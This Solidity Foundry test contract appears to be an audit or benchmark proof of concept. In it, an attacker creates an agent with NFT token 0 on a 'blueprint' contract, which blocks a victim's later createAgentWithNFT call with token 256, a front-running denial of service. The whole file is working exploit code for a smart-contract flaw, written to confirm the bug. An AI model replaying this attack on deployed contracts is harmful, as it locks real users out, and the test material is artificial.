// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9105_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address attacker = address(0xA77AC);
        address victim = address(0x71C71);
        _attacker(attacker);
        _victim(victim);

        nft.mint(attacker, 0);
        nft.mint(victim, 256);
        nft.mint(victim, 257);

        _probeBefore(victim, 257, 100);
        _attack(attacker, 0, 101);
        _probeAfter(victim, 256, 102);
    }

    function _probeBefore(address victim, uint256 tokenId, uint256 pid) internal {
        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            bytes32(pid), "proposal", address(0), "url", tokenId
        );
        vm.prank(victim);
        (bool ok,) = _probe("victimCreate256", address(blueprint), data);
        assertTrue(ok, "before probe failed");
    }

    function _attack(address attacker, uint256 tokenId, uint256 pid) internal {
        vm.prank(attacker);
        blueprint.createAgentWithNFT(bytes32(pid), "proposal", address(0), "url", tokenId);
    }

    function _probeAfter(address victim, uint256 tokenId, uint256 pid) internal {
        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            bytes32(pid), "proposal", address(0), "url", tokenId
        );
        vm.prank(victim);
        (bool ok,) = _probe("victimCreate256", address(blueprint), data);
        assertFalse(ok, "victim was not blocked");
    }
}
